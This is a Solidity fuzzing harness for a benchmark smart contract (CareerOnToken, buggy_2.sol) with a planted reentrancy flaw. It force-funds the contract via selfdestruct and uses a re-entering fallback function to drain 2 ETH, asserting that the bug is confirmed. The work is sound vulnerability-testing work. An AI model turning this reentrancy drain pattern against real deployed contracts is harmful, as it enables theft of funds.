// Echidna harness for benchmark reentrancy contract buggy_2.sol (CareerOnToken).
//
// Target bug: bug_re_ent13() sends 1 ETH via call.value BEFORE flipping its
// one-shot guard (not_called_re_ent13), so it can be re-entered to drain more
// than the intended single payout.
//
// CAVEAT: CareerOnToken has no payable function, so on-chain it could never hold
// ETH and this bug could not fire. The harness force-funds it (via selfdestruct)
// purely to demonstrate that the *pattern* is re-entrant. Run with assertion mode.
pragma solidity ^0.5.1;

import "../experiments/ge-sc-data/source_code/reentrancy/source_files/buggy_2.sol";

// Force-funds a contract that has no payable function.
contract Funder {
    constructor(address payable target) public payable {
        selfdestruct(target);
    }
}

contract ReentrancyHarness {
    CareerOnToken public target;
    uint256 public stolen;

    constructor() public payable {
        target = new CareerOnToken(1000000, 18);  // constructor args: initialAmount, decimals (irrelevant to the bug)
        // give the target 3 ETH so its 1-ETH payouts can actually execute
        (new Funder).value(3 ether)(address(uint160(address(target))));
    }

    function attack() public {
        target.bug_re_ent13();
        // intended behaviour: at most ONE 1-ETH payout. Reentrancy drains more.
        assert(stolen <= 1 ether); // assertion fails => reentrancy CONFIRMED
    }

    function() external payable {
        stolen += msg.value;
        if (stolen < 2 ether) {
            target.bug_re_ent13(); // bounded re-entry (drains 2 ETH, avoids revert)
        }
    }
}
